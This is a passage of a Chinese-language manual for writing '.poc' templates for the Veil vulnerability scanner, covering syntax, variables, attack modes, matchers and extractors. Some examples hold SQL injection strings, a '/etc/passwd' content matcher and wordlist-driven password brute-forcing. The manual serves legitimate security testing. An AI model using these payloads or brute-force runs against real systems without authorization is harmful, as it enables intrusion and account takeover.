# Veil PoC 编写完全手册

> 适用版本：Veil v1.2.4 | 文件扩展名：`.poc` | 编码：UTF-8

---

## 目录

1. [文件整体结构](#1-文件整体结构)
2. [行前缀速查表](#2-行前缀速查表)
3. [元数据（`## `）](#3-元数据)
4. [变量定义（`#$ `）](#4-变量定义)
   - 4.1 [单值变量](#41-单值变量)
   - 4.2 [多值变量（管道符分隔）](#42-多值变量管道符分隔)
   - 4.3 [文件加载变量（@file）](#43-文件加载变量file)
   - 4.4 [攻击模式（attack）](#44-攻击模式attack)
   - 4.5 [变量优先级与解析规则](#45-变量优先级与解析规则)
5. [HTTP 请求块](#5-http-请求块)
   - 5.1 [请求行](#51-请求行)
   - 5.2 [请求头](#52-请求头)
   - 5.3 [请求体 Body](#53-请求体-body)
   - 5.4 [请求级指令（`#@ `）](#54-请求级指令)
6. [匹配器（Matcher）完整参考](#6-匹配器matcher完整参考)
   - 6.1 [左值（LHS）完整列表](#61-左值lhs完整列表)
   - 6.2 [运算符完整列表](#62-运算符完整列表)
   - 6.3 [逻辑运算符与优先级](#63-逻辑运算符与优先级)
   - 6.4 [每个运算符详解](#64-每个运算符详解)
   - 6.5 [多条 Matcher 与 condition](#65-多条-matcher-与-condition)
7. [提取器（Extractor）完整参考](#7-提取器extractor完整参考)
   - 7.1 [提取来源（from）完整列表](#71-提取来源from完整列表)
   - 7.2 [提取方法完整列表](#72-提取方法完整列表)
   - 7.3 [提取器参数完整列表](#73-提取器参数完整列表)
   - 7.4 [各方法详解](#74-各方法详解)
8. [占位符与模板引擎](#8-占位符与模板引擎)
   - 8.1 [内置变量完整列表](#81-内置变量完整列表)
   - 8.2 [内置函数完整列表](#82-内置函数完整列表)
   - 8.3 [每个函数详解](#83-每个函数详解)
   - 8.4 [嵌套与迭代解析规则](#84-嵌套与迭代解析规则)
9. [多请求链式 PoC（`---`）](#9-多请求链式-poc)
   - 9.1 [链式执行规则（默认模式）](#91-链式执行规则默认模式)
   - 9.2 [首匹配停止模式（stop_scan）](#92-首匹配停止模式stop_scan)
10. [OOB 带外回调系统](#10-oob-带外回调系统)
    - 10.1 [工作原理](#101-工作原理)
    - 10.2 [Provider 优先级与自动选择](#102-provider-优先级与自动选择)
    - 10.3 [OOB 自动检测逻辑](#103-oob-自动检测逻辑)
    - 10.4 [在 PoC 中使用 OOB](#104-在-poc-中使用-oob)
    - 10.5 [OOB 占位符说明](#105-oob-占位符说明)
    - 10.6 [OOB 轮询参数](#106-oob-轮询参数内置不可在-poc-中修改)
    - 10.7 [完整 OOB 示例](#107-完整-oob-示例)
11. [内置 Shiro 检测系统](#11-内置-shiro-检测系统)
12. [内置 JNDI / Log4j / Fastjson 攻击函数](#12-内置-jndi--log4j--fastjson-攻击函数)
13. [内置 AES 加解密与 Java 反序列化](#13-内置-aes-加解密与-java-反序列化)
14. [注释规则](#14-注释规则)
15. [解析器行为与边界规则](#15-解析器行为与边界规则)
16. [内置字典与自动注入系统](#16-内置字典与自动注入系统)
17. [完整综合示例](#17-完整综合示例)
18. [常见错误与正确写法对照表](#18-常见错误与正确写法对照表)

---

## 1. 文件整体结构

```

  ## id: CVE-2021-44228                   ← 模板唯一 ID    
  ## name: Log4j2 RCE                     ← 模板名称       
  ## author: hack007x                     ← 作者           
  ## severity: critical                   ← 严重级别       
  ## cve: CVE-2021-44228                  ← CVE 编号       
  ## tags: log4j,rce,java                 ← 标签           
  ## description: ...                     ← 漏洞描述       
  ## affects: Apache Log4j 2.x            ← 影响范围       
  ## reference: https://...               ← 参考链接       
  ## cvss-score: 10.0                     ← CVSS 评分      
  ## shodan-query: ...                    ← Shodan 搜索语法 
  ## fofa-query: ...                      ← FOFA 搜索语法   
  ## verification: true                   ← 是否已验证      
                                                      
  #$ payload = "test"                     ← 单值变量       
  #$ path = /a | /b | /c                  ← 多值变量       
  #$ user = @file(users.txt)              ← 文件加载变量    
                                                      
  METHOD /path HTTP/1.1                   ← HTTP 请求行（必须）        
  Header-Name: value                      ← 请求头（可选）             
                                          ← 空行（分隔头与体）         
  请求体内容                              ← Body（可选）               
                                                      
  #@ attack: sniper                       ← 攻击模式（可选）           
  #@ directive: value                     ← 请求级指令                 
  #> extract: name=X,...                  ← 提取器                     
                                                      
  ---                                     ← 多请求分隔符               
                                                      
  METHOD /path2 HTTP/1.1 ← 第二个请求块               
  ...                                                 

```

**核心解析规则：**

- 文件内容按 `---`（独占一行，允许前后有空白字符）分割为多个**请求块（block）**
- 每个块内部按顺序经历四个状态：`Pre → Headers → Body → Directives`
- 状态一旦进入 Directives 就不会回退，Body 和 Headers 已关闭
- 全局的 `##` 和 `#$` 在任何状态下都可以出现，效果等同于写在文件顶部
- 文件编码统一为 UTF-8，行尾 `\r\n` 和 `\r` 会自动转为 `\n`

---

## 2. 行前缀速查表

| 前缀    | 必须有空格 | 作用                         | 可出现的位置     |
|---------|-----------|------------------------------|-----------------| 
| `## `   | ✅ 必须   | 元数据字段                    | 任意位置        |
| `#$ `   | ✅ 必须   | 变量定义                      | 任意位置        |
| `#@ `   | ✅ 必须   | 请求指令 / 匹配器 / 攻击模式   | 请求头区或指令区 |
| `#> `   | ✅ 必须   | 提取器                        | 请求头区或指令区 |
| `# `    | —         | 普通注释，整行被忽略           | 任意位置        |
| `#`     | —         | 空注释行，整行被忽略           | 任意位置        |
| `---`   | —         | 多请求块分隔符（独占一行）     | 块与块之间      |

> ⚠️ **前缀后面必须有一个空格。**
> `##name:` 会被解析器**静默忽略**（不报错，也不处理）。
> `#@matcher:` 同理。
> `@ condition: and`（漏掉 `#`）同样被**静默忽略**。
> 验证器（`-validate`）会检测这些错误并报告。

---

## 3. 元数据

格式：`## 字段名: 值`

元数据描述这个 PoC 的身份信息，同时可用于命令行 `-id`、`-severity`、`-tags`、`-cve` 参数过滤模板。

### 所有支持的元数据字段

| 字段名          | 类型       | 说明                                               | 是否必填          |
|----------------|------------|--------------------------------------------------|------------------|
| `id`           | 字符串     | 模板唯一标识符，用于 `-id` 过滤                     | ✅ **必填**       |
| `name`         | 字符串     | 模板显示名称；缺失时结果中显示文件路径              | ✅ **必填**       |
| `author`       | 字符串     | 模板作者                                           | ✅ **必填**       |
| `severity`     | 枚举       | 严重级别，见下方枚举值                             | ✅ **必填**       |
| `cve`          | 字符串     | CVE 编号，建议格式 `CVE-YYYY-NNNNN`               | 否               |
| `tags`         | 逗号列表   | 标签，多个用英文逗号分隔，可用 `-tags` 过滤        | 否               |
| `description`  | 字符串     | 漏洞描述，仅供阅读，不影响扫描逻辑                 | 否               |
| `affects`      | 字符串     | 受影响的软件及版本范围                             | 否               |
| `reference`    | 字符串     | 参考链接；可以写多行，每行一个 `## reference: URL` | 否               |
| `references`   | 字符串     | 同 `reference`，两者完全等效                       | 否               |
| `cvss-score`   | 浮点数     | CVSS 评分，范围 0.0 ~ 10.0                        | 否               |
| `shodan-query` | 字符串     | Shodan 搜索语法（仅供参考，不影响扫描）            | 否               |
| `fofa-query`   | 字符串     | FOFA 搜索语法（仅供参考，不影响扫描）              | 否               |
| `verification` | 枚举       | 是否已验证，值为 `true` 或 `false`                 | 否               |

> **必填字段说明：** `id`、`name`、`author`、`severity` 这四个字段是必填的。如果缺少任何一个，验证模式（`-validate`）会报 ERROR，扫描模式下该模板会被跳过并打印 `[SKIP]` 提示。

### `severity` 的合法枚举值

| 值         | 含义     | 终端颜色 |
|----------|----------|--------|
| `critical` | 严重     | 红色    |
| `high`     | 高危     | 黄色    |
| `medium`   | 中危     | 蓝色    |
| `low`      | 低危     | 青色    |
| `info`     | 信息     | 绿色    |

> 解析器对 severity 执行 `strings.ToLower(val)`，所以写 `High` 也能被解析，但推荐统一小写。

### 完整元数据示例

```poc
## id: CVE-2000-0760
## name: Jakarta Tomcat 3.1 and 3.0 - Information Disclosure
## author: hack007x
## severity: medium
## cve: CVE-2000-0760
## tags: cve,cve2000,jakarta,tomcat,exposure
## description: Jakarta Tomcat 3.1 and 3.0 under Apache contain a vulnerability in the Snoop servlet that reveals sensitive system information when a remote attacker requests a nonexistent URL with a .snp extension.
## affects: Apache Tomcat 3.0, 3.1
## reference: https://www.exploit-db.com/exploits/20132
## reference: https://nvd.nist.gov/vuln/detail/CVE-2000-0760
## cvss-score: 6.4
## shodan-query: cpe:"cpe:2.3:a:apache:tomcat"
## fofa-query: body="apache tomcat" | body="jk status manager"
## verification: true
```

---

## 4. 变量定义

格式：`#$ 变量名 = 值`

变量系统支持三种定义方式：单值变量、多值变量（管道符分隔）、文件加载变量。

### 4.1 单值变量

最基本的变量定义方式，一个变量名对应一个固定值。

**格式：**

```
#$ 变量名 = 值
#$ 变量名 = "值"
#$ 变量名 = '值'
```

**规则：**

- 变量名必须是合法标识符：以字母或下划线开头，后跟字母、数字、下划线（正则：`[A-Za-z_][A-Za-z0-9_]*`）
- 值可以用双引号 `"..."` 或单引号 `'...'` 包裹，也可以不加引号
- 引号剥离：只剥除**首尾**配对的引号，且仅当值内部**不含 `|`** 时剥除（含 `|` 的视为多值变量）
- 值中可以包含 `{{其他变量}}` 占位符（在运行时解析，不是在定义时解析）
- 可在请求路径、请求头、请求体中通过 `{{变量名}}` 引用
- 变量名**区分大小写**（查找时先精确匹配，再进行大小写不敏感的回退匹配）
- 定义在 `#$` 中的变量**优先级低于**提取器提取到的同名变量（提取器的值会覆盖）
- `#$` 可以出现在文件的任何位置（Pre、Headers、Body、Directives 区均可）

**示例：**

```poc
#$ path = /api/v1/users
#$ payload = "admin' OR '1'='1"
#$ token = Bearer_test123
#$ marker = {{random_str(12)}}
```

### 4.2 多值变量（管道符分隔）

当一个变量需要尝试多个不同的值时，使用 `|`（管道符）分隔多个值。运行时会根据**攻击模式**对每个值逐一尝试。

**格式：**

```
#$ 变量名 = 值1 | 值2 | 值3
```

**规则：**

- 管道符 `|` 前后的空白字符会被自动去除
- 每个值可以单独加引号，也可以不加
- 值不能为空（空值会被自动过滤）
- **如果分割后只剩一个非空值，会自动退化为普通单值变量**（不进入多值迭代逻辑）
- 多值变量的第一个值作为默认值，兼容单值引用场景
- 运行时引擎会自动遍历所有值，**任一值命中即判定漏洞存在**
- sniper 模式下同一变量的重复组合会被自动去重（dedup）

**示例：**

```poc
#$ search_path = /wp-json/wp/v2/users?search=@ | /?rest_route=/wp/v2/users&search=@
#$ sqli_payload = "' OR '1'='1" | "' OR 1=1--" | "admin'--"
#$ admin_path = /admin | /manager | /console | /admin.php | /wp-admin
```

### 4.3 文件加载变量（@file）

当需要从外部文件加载大量值时（如用户名字典、密码字典），使用 `@file()` 语法从文本文件中读取。

**格式：**

```
#$ 变量名 = @file(文件路径)
#$ 变量名 = @file("文件路径")
#$ 变量名 = @file('文件路径')
```

**规则：**

- 文件路径可以是绝对路径或相对路径
- 路径分隔符同时支持正斜杠 `/` 和反斜杠 `\`（均会被自动转为当前系统分隔符）
- 相对路径的解析顺序（优先级从高到低）：
  1. 模板文件所在目录（精确查找）
  2. 从模板目录开始**逐级向上遍历父目录**，每级目录拼接路径后查找
  3. 当前工作目录（最终兜底）
- 这意味着模板 `veil_poc/wordpress/CVE-xxx.poc` 可直接写 `@file(wordlists/pass.txt)` 自动找到 `veil_poc/wordlists/pass.txt`，无需写绝对路径
- 文件中每行一个值，自动去除首尾空白
- 空行和以 `#` 开头的注释行会被自动跳过
- 文件不存在或无法读取时，变量值列表为空（不会报错中断）
- 加载后行为与多值变量完全一致（根据攻击模式遍历）
- 第一行的值作为默认值

**示例：**

```poc
#$ password = @file(wordlists/top100.txt)
#$ user = @file(/absolute/path/to/users.txt)
#$ payload = @file("../payloads/sqli.txt")
```

### 4.4 攻击模式（attack）

当模板中存在**多个多值变量**时，攻击模式决定它们如何组合。通过 `#@ attack:` 指令设置。

> **注意：** `#@ attack:` 是唯一一个可以写在请求行**之前**（Pre 区）的 `#@` 指令。其他 `#@` 指令写在请求行之前会被验证器报 ERROR 并被解析器静默忽略。

#### 三种攻击模式详解

| 模式          | 说明                     | 请求数量                                  | 适用场景             |
|-------------|------------------------|-----------------------------------------|--------------------| 
| `sniper`    | 逐个变量迭代，其余保持默认值 | 各变量值总数之和（去重后）                | 单变量多路径枚举     |
| `pitchfork` | 所有变量同步步进（zip）    | 最短变量列表的长度                         | 用户名-密码配对      |
| `clusterbomb` | 笛卡尔积全组合          | 各变量值数量的乘积（上限 10,000）          | 弱口令爆破          |

> ⚠️ **安全限制：** 笛卡尔积组合数上限为 **10,000 次**，超过此限制后多余的组合会被截断。

### 4.5 变量优先级与解析规则

变量在运行时按以下优先级解析（从高到低）：

| 优先级 | 来源                  | 说明                                           |
|-------|-----------------------|----------------------------------------------|
| 1（最高）| 提取器提取的变量       | 前一个请求的 `#> extract:` 提取到的值           |
| 2     | 多值变量当前迭代值      | `#$` 定义的多值变量在当前迭代轮次中的值         |
| 3     | 单值变量               | `#$` 定义的普通变量值                          |
| 4     | 内置 URL 变量          | `{{Hostname}}`、`{{BaseURL}}` 等              |
| 5（最低）| 内置动态变量           | `{{random_ua}}`、`{{timestamp}}` 等           |

---

## 5. HTTP 请求块

### 5.1 请求行

格式：`METHOD /path` 或 `METHOD /path HTTP/1.1`（HTTP 版本号部分被解析器忽略，仅取前两个字段）

**HTTP 方法必须全大写**。支持的全部方法（9 种）：

| 方法        | 说明                   |
|-----------|----------------------|
| `GET`     | 获取资源               |
| `POST`    | 提交数据               |
| `PUT`     | 更新资源               |
| `DELETE`  | 删除资源               |
| `PATCH`   | 部分更新               |
| `HEAD`    | 只获取响应头            |
| `OPTIONS` | 查询服务器支持的方法     |
| `TRACE`   | 回显请求（调试）        |
| `CONNECT` | 建立隧道               |

> 方法名必须是上表中的精确大写形式。`get`、`Get`、`gET` 均不被识别。

**路径规则：**

- 相对路径（如 `/admin/users`）：自动拼接到目标 URL 的 `scheme://host` 后面
- 绝对 URL（如 `https://other.com/api`）：直接使用，完全忽略目标 URL
- 路径中可使用任意 `{{变量}}` 占位符

### 5.2 请求头

紧跟请求行之后，格式为 `Header-Name: 值`，每行一个。

- Header 名和值都支持 `{{变量}}` 占位符
- 以第一个 `:` 为分隔符
- 遇到**空行**时：转入 Body 状态
- 遇到 `#@ ` 或 `#> ` 时：直接转入 Directives 状态（跳过 Body）

### 5.3 请求体 Body

请求头与 Body 之间必须有**一个空行**。Body 内容直到遇到第一个 `#@ ` 或 `#> ` 行为止。

- Body 支持任意文本格式：JSON、XML、表单数据、原始文本等
- Body 中支持 `{{变量}}` 占位符
- 最终 Body 会经过 `strings.TrimSpace` 处理
- Body 中的多行之间使用 `\r\n` 连接（HTTP 标准换行）
- **注意**：在 Body 区中，`## ` 和 `#$ ` 行**不会被识别**为元数据或变量定义，而是作为 Body 内容的一部分。只有 `#@ ` 和 `#> ` 能终止 Body 区并转入 Directives 状态

### 5.4 请求级指令

每个 `#@ ` 行指定一条指令，作用于**当前请求块**。

#### 全部支持的指令键

| 指令键              | 值类型                         | 默认值    | 说明                                               |
|-------------------|-------------------------------|---------|--------------------------------------------------|
| `matcher`         | 表达式字符串                   | 无      | 添加一条匹配规则（详见第 6 节）                    |
| `condition`       | `and` / `or`                  | `and`   | 控制多条 matcher 之间的逻辑关系                   |
| `follow_redirects`| 布尔值                        | `false` | 是否跟随 HTTP 重定向（默认不跟随）                |
| `timeout`         | 整数（秒）                     | `10`    | 本请求的超时时间，覆盖全局 `-timeout`             |
| `oob`             | `dns` / `http`                | 无      | 声明期望的 OOB 带外回调类型                       |
| `attack`          | 攻击模式枚举                   | `sniper`| **模板级**。多值变量的组合方式（详见第 4.4 节）。可写在 Pre 区（请求行之前） |
| `stop_scan`       | 布尔值                        | `false` | **请求级**。设为 `true` 时，多值变量迭代中该请求首次匹配即停止迭代，继续执行后续请求链 |

> 指令键名会被转为小写后匹配，所以 `Matcher` 和 `MATCHER` 等同于 `matcher`。

> **`follow_redirects` 接受值：** `true`、`1`、`yes` → 跟随重定向；`false`、`0`、`no` → 不跟随。默认值为 false。如果命令行全局指定了 `-follow-redirects`，则即使模板中未设置，所有请求也会跟随重定向（全局标志与模板指令取**逻辑或**）。最大重定向次数为 10。

> **`stop_scan` 接受值：** `true`、`1`、`yes` → 启用首匹配停止；`false`、`0`、`no` → 禁用（同默认行为）。

> **`timeout` 必须是纯整数字符串。** 非整数值（如 `10s`）会静默忽略，保持默认值 10 秒。在 runner 内部，timeout 通过 `context.WithTimeout` 在每次请求时动态应用。

---

## 6. 匹配器（Matcher）完整参考

格式：`#@ matcher: 表达式`

匹配器用于判断 HTTP 响应是否符合漏洞特征。**只有所有请求块的所有匹配器全部通过，才最终判定为漏洞存在。**

### 6.1 左值（LHS）完整列表

| 左值写法                          | 说明                                                     | 数据类型 |
|----------------------------------|--------------------------------------------------------|--------|
| `status_code`                    | HTTP 响应状态码                                          | 整数    |
| `status`                         | 同 `status_code`，完全等效                               | 整数    |
| `body`                           | 完整的响应体文本                                         | 字符串  |
| `url`                            | 最终响应的 URL（跟随重定向后的实际 URL）                  | 字符串  |
| `oob_received`                   | 是否收到 OOB 带外回调                                    | 布尔值  |
| `response_time`                  | 本次请求的响应延迟（秒，浮点数）                          | 浮点数  |
| `content_length`                 | 响应体字节长度（`len(body)`）                            | 整数    |
| `body_length`                    | 同 `content_length`，完全等效                            | 整数    |
| `header["Header-Name"]`          | 指定响应头的值（Header 名不区分大小写）                   | 字符串（多值时按值列表匹配） |
| `header['Header-Name']`          | 同上，支持单引号                                         | 字符串（多值时按值列表匹配） |
| `headers["Header-Name"]`         | 同上，`header` 和 `headers` 等效                        | 字符串（多值时按值列表匹配） |
| `headers.header-name`            | 点号语法，Header 名转为小写后查找                         | 字符串（多值时按值列表匹配） |
| `header.header-name`             | 同上                                                     | 字符串（多值时按值列表匹配） |
| _提取器变量名_                    | 通过 `#> extract:` 提取到的变量可直接作为左值引用          | 字符串  |

> **多值响应头语义（重要）：** 当响应头存在多个同名字段时（如多行 `Set-Cookie`），匹配规则如下：
> - `contains`、`==`、`matches`、`starts_with`、`ends_with` 等正向运算符：**任意一个**值满足条件即为 `true`。
> - `not_contains`：**全部**值均不包含时才为 `true`（即所有值都不包含才算"不含"）。
> - `!=`：**全部**值均不等于右值时才为 `true`。

> **提取器变量作为左值：** 查找规则：先区分大小写精确匹配，再不区分大小写回退匹配。

### 6.2 运算符完整列表

运算符按照解析器的匹配优先级排列（从最先匹配到最后匹配）：

| 运算符          | 匹配优先级 | 适用类型     | 区分大小写 | 说明                                               |
|---------------|----------|------------|----------|----------------------------------------------------| 
| `not_contains`| 1（最先） | 字符串       | ❌ 否    | 左值不包含右值子串                                  |
| `starts_with` | 2        | 字符串       | ✅ 是    | 左值以右值开头                                      |
| `ends_with`   | 3        | 字符串       | ✅ 是    | 左值以右值结尾                                      |
| `version_le`  | 4        | 版本字符串   | —        | 语义化版本比较：左值 ≤ 右值                         |
| `version_ge`  | 5        | 版本字符串   | —        | 语义化版本比较：左值 ≥ 右值                         |
| `version_lt`  | 6        | 版本字符串   | —        | 语义化版本比较：左值 < 右值                         |
| `version_gt`  | 7        | 版本字符串   | —        | 语义化版本比较：左值 > 右值                         |
| `version_eq`  | 8        | 版本字符串   | —        | 语义化版本比较：左值 == 右值                        |
| `version_ne`  | 9        | 版本字符串   | —        | 语义化版本比较：左值 != 右值                        |
| `contains`    | 10       | 字符串       | ❌ 否    | 左值包含右值子串                                    |
| `matches`     | 11       | 字符串       | ❌ 否    | 左值匹配正则表达式                                  |
| `==`          | 12       | 整数/浮点/字符串/布尔 | ✅ 是 | 完全相等                                   |
| `!=`          | 13       | 整数/浮点/字符串/布尔 | ✅ 是 | 不等于                                     |
| `<=`          | 14       | 整数/浮点/版本† | —     | 小于等于                                           |
| `>=`          | 15       | 整数/浮点/版本† | —     | 大于等于                                           |
| `<`           | 16       | 整数/浮点/版本† | —     | 小于                                               |
| `>`           | 17（最后）| 整数/浮点/版本† | —     | 大于                                               |

> **版本†：** 标准比较运算符 `<`、`>`、`<=`、`>=` 会自动检测两侧是否为版本号格式（正则：`^\d+([._]\d+)+`，即至少包含一个 `.` 或 `_` 分隔的数字段，如 `1.2.3`、`10_0_1`），若是则执行语义化版本比较。因此 `version < "1.1.8"` 和 `version version_lt "1.1.8"` 效果相同。若版本格式不匹配，则回退为字典序字符串比较。

> **文字运算符**必须前后有空白字符。**符号运算符**前后允许有空白也允许没有。

### 6.3 逻辑运算符与优先级

| 运算符      | 优先级（从高到低） | 说明                             |
|-----------|--------------|--------------------------------|
| `(...)` 括号 | 最高         | 强制提升括号内表达式的优先级      |
| `not ` 前缀 | 高           | 单词形式的 NOT，后跟空格          |
| `!` 前缀   | 高           | 符号形式的 NOT（不能用于 `!=`）   |
| `&&`      | 中           | 与（AND）                        |
| `\|\|`    | 低           | 或（OR）                         |

**求值顺序：** 先分割 `||` → 再分割 `&&` → 处理 `not`/`!` 前缀和括号。括号、引号、正则 `/pattern/` 内的 `||`/`&&` 不会被分割。

### 6.4 每个运算符详解

#### `==`（等于）

```poc
#@ matcher: status_code == 200
#@ matcher: body == "OK"
#@ matcher: oob_received == true
#@ matcher: header["server"] == "nginx"
```

#### `!=`（不等于）

```poc
#@ matcher: status_code != 404
#@ matcher: body != ""
```

#### `<`、`>`、`<=`、`>=`（数值 / 浮点 / 版本比较）

自动判定数据类型：整数 → 浮点 → 版本 → 字典序字符串回退。

```poc
#@ matcher: status_code >= 200 && status_code < 300
#@ matcher: content_length > 1024
#@ matcher: response_time > 10
#@ matcher: version < "1.1.8"
```

#### `response_time`（响应延迟检测）

浮点数类型（float64），单位秒。典型场景：SQL 盲注延迟、命令盲注 `sleep` 验证。

```poc
#@ matcher: response_time > 10
#@ matcher: response_time >= 9.5 && status_code == 200
```

> **重要：** 使用 `response_time` 时务必设置 `#@ timeout:` 大于延迟阈值，否则请求会先超时。

#### `content_length` / `body_length`

响应 Body 的字节长度（整数类型）。

```poc
#@ matcher: content_length > 0
#@ matcher: body_length > 10240
```

#### 版本比较运算符 `version_lt` / `version_gt` / `version_le` / `version_ge` / `version_eq` / `version_ne`

**比较规则：**

- 按 `.`、`-` 和 `_` 分段，每段优先数字比较，非数字段走字典序
- 自动去除前导 `v` / `V`
- 缺失段视为 `0`：`2.0` == `2.0.0`
- 预发布标签字典序比较：`1.0.0-alpha` < `1.0.0-beta` < `1.0.0-rc1`
- `_` 作为分隔符同 `.`：`12_8_8_2585` 等同于 `12.8.8.2585`
- **空值保护**：若提取器未提取到版本号（左值为空字符串），版本比较运算符直接返回 `false`，避免空字符串被误判为"小于任何版本"导致误报

```poc
#> extract: name=nginx_ver, from=headers, regex=/nginx\/([0-9]+\.[0-9]+\.[0-9]+)/, group=1
#@ matcher: nginx_ver version_ge "1.0.0"
#@ matcher: nginx_ver version_lt "1.25.4"
```

#### `contains`（包含，不区分大小写）

```poc
#@ matcher: body contains "root:x:0:0"
#@ matcher: header["content-type"] contains "application/json"
```

#### `not_contains`（不包含，不区分大小写）

```poc
#@ matcher: body not_contains "Access Denied"
```

#### `matches`（正则匹配）

自动添加 `(?is)` 标志（忽略大小写，点号匹配换行符）。正则用 `/pattern/` 包裹。

```poc
#@ matcher: body matches /root:\w+:\d+:\d+/
#@ matcher: body matches /\{"token":"[a-f0-9]{32}"\}/
```

#### `starts_with`（以…开头，区分大小写）

```poc
#@ matcher: body starts_with "{"
#@ matcher: body starts_with "<?xml"
```

#### `ends_with`（以…结尾，区分大小写）

```poc
#@ matcher: body ends_with "}"
#@ matcher: url ends_with ".php"
```

#### `not` / `!`（非，前缀写法）

```poc
#@ matcher: not body contains "permission denied"
#@ matcher: !body contains "login required"
#@ matcher: not (status_code == 200 && body contains "ok")
```

#### 字符串右值的转义序列

当右值用引号包裹时，支持以下转义：

| 写法    | 含义         |
|-------|------------|
| `\n`  | 换行符       |
| `\t`  | Tab 键      |
| `\r`  | 回车符       |
| `\\`  | 字面反斜杠 `\` |
| `\"`  | 字面双引号 `"` |
| `\'`  | 字面单引号 `'` |

> ⚠️ **重要提示：** matcher 表达式中的引号剥离和转义由 `stripQuotes` 函数处理，支持 `\"`。但 **`contains` 运算符的右值**通常直接从 `splitCondition` 分割得到，如果右值格式复杂，建议使用 `matches` 正则或单引号包裹来避免歧义。

### 6.5 多条 Matcher 与 condition

| condition 值 | 语义                                              |
|------------|--------------------------------------------------|
| `and`（默认）| 所有 matcher 全部为 true，才认为该请求通过         |
| `or`       | 任意一个 matcher 为 true，就认为该请求通过         |

```poc
# AND 示例
#@ condition: and
#@ matcher: status_code == 200
#@ matcher: body contains "admin_panel"

# OR 示例
#@ condition: or
#@ matcher: body contains "SQL syntax"
#@ matcher: body contains "ORA-01756"
#@ matcher: body contains "mysql_fetch"
```

---

## 7. 提取器（Extractor）完整参考

格式：`#> extract: key=value, key=value, ...`

提取器从 HTTP 响应中抓取一个值，存入指定变量名，供**后续请求块**或**当前请求的 matcher** 通过 `{{变量名}}` 或左值引用。

### 7.1 提取来源（from）完整列表

| `from` 值                    | 说明                                                 |
|----------------------------|------------------------------------------------------|
| `body`（默认）               | 完整响应体文本                                        |
| `url`                      | 最终响应的 URL（跟随重定向后的实际地址）                |
| `status_code` / `status`   | HTTP 状态码（字符串形式，如 `"200"`）                  |
| `header` / `headers`       | 所有响应头拼接成的字符串（`key: value\n` 逐行）        |
| `header["Header-Name"]`    | 指定响应头的值（不区分大小写）；多值头时逐个值尝试提取，首个非空结果获胜 |
| `headers.header-name`      | 点号语法，效果同上                                    |
| `variable` / `var`         | **从当前模板变量中读取**（不解析响应，直接查变量表）。配合 `kval=变量名` 指定要读取的变量名；若省略 `kval`，则使用 `name` 本身作为键名。见下方详解 |

> **`from=variable` 详解：** 此来源不访问 HTTP 响应，而是直接从当前运行时的模板变量表中取值，可用于将一个变量的值"转存"为另一个名称，或在链式 PoC 中将前一步的提取结果重命名后传递。
>
> ```poc
> # 将变量 raw_token 经过 Base64 解码后存入 decoded_token
> #> extract: name=raw_token, from=body, json=$.token
> #> extract: name=decoded_token, from=variable, kval=raw_token
> ```
>
> 等同于：`decoded_token = vars["raw_token"]`（若 `kval` 省略则 `decoded_token = vars["decoded_token"]`）

### 7.2 提取方法完整列表

| 方法关键字 | 参数写法         | 说明                              |
|-----------|----------------|----------------------------------|
| `regex`   | `regex=/pattern/` | 正则表达式提取，自动加 `(?is)` 标志 |
| `json`    | `json=$.path`  | JSON 路径提取                     |
| `kval`    | `kval=key`     | Key=Value 格式提取（或指定变量名，配合 `from=variable` 使用）|
| `xpath`   | `xpath=//path` | XPath 提取（当前为**空实现**）      |

**方法选择优先级：** `regex` > `json` > `xpath` > `kval`

### 7.3 提取器参数完整列表

| 参数名       | 是否必填 | 默认值    | 说明                                              |
|------------|--------|---------|--------------------------------------------------|
| `name`     | ✅ 必填  | —       | 变量名，用于后续 `{{变量名}}` 引用                  |
| `from`     | 否      | `body`  | 提取来源（见 7.1 完整列表）                        |
| `regex`    | 见说明  | —       | 正则表达式（四种方法之一）                         |
| `json`     | 见说明  | —       | JSON 路径（四种方法之一）                          |
| `xpath`    | 见说明  | —       | XPath 表达式（空实现）                            |
| `kval`     | 见说明  | —       | Key 名称（四种方法之一）；在 `from=variable` 时作为变量名使用 |
| `group`    | 否      | `1`     | 正则捕获组编号，`0`=整个匹配，`1`=第一捕获组       |
| `internal` | 否      | `false` | 设为 `true` 或 `1` 时，该变量不输出到报告          |

### 7.4 各方法详解

#### `regex`（正则提取）

```poc
#> extract: name=csrf, from=body, regex=/name="csrf_token" value="([^"]+)"/, group=1
#> extract: name=version_line, from=body, regex=/Apache\/[\d.]+/, group=0
#> extract: name=redirect_url, from=header["location"], regex=/(.+)/, group=1
```

#### `json`（JSON 路径提取）

- 路径格式：`$.field.subfield` 或 `field.subfield`
- 支持数组下标：`$.users.0.name`
- JSON key 匹配**区分大小写**

```poc
#> extract: name=token, from=body, json=$.data.access_token
#> extract: name=first_user, from=body, json=$.users.0.email
```

#### `kval`（Key=Value 提取）

- 正则模式：`(?i)KEY\s*[=:]\s*([^\s,;&'"<>]+)`
- Key 匹配**不区分大小写**

```poc
#> extract: name=session, from=body, kval=PHPSESSID
#> extract: name=server_info, from=headers, kval=Server
```

#### `from=variable`（变量读取）

从当前模板变量表中直接读取，不解析响应。配合 `kval` 指定源变量名。

```poc
# 将已提取的 raw_jwt 转存为 auth_header（供后续请求使用）
#> extract: name=auth_header, from=variable, kval=raw_jwt
```

#### `internal`（内部变量）

标记为 internal 的变量不出现在报告中，但可在后续请求中引用。

```poc
#> extract: name=auth_token, from=body, json=$.token, internal=true
```

---

## 8. 占位符与模板引擎

格式：`{{表达式}}`

占位符可以出现在：请求路径、请求头（键名和值）、请求体。**不能**出现在匹配器表达式内部。

### 8.1 内置变量完整列表

以下变量由 Veil 在扫描时根据**目标 URL** 自动生成，无需 `#$` 定义。

| 变量名           | 说明                                                | 示例（目标：`https://example.com:8080/app`）|
|----------------|---------------------------------------------------|------------------------------------------|
| `{{Hostname}}`  | 仅主机名，不含端口                                  | `example.com`                            |
| `{{Host}}`      | 主机名:端口                                         | `example.com:8080`                       |
| `{{BaseURL}}`   | `scheme://host:port`                              | `https://example.com:8080`               |
| `{{RootURL}}`   | 同 `BaseURL`，完全等效                             | `https://example.com:8080`               |
| `{{Scheme}}`    | 协议部分                                           | `https`                                  |
| `{{Port}}`      | 端口号字符串（默认 https→443，http→80）              | `8080`                                   |
| `{{Path}}`      | URL 路径部分（若无路径，值为 `/`）                  | `/app`                                   |
| `{{random_ua}}` | 每次调用随机返回 5 个 UA 字符串中的一个              | `Mozilla/5.0 ...`                        |
| `{{timestamp}}` | 当前 Unix 时间戳（十进制整数字符串）                | `1711900000`                             |
| `{{random_token}}` | 随机 16 字符十六进制 Token（每次不同）            | `a3f2b8c901e4d567`                       |
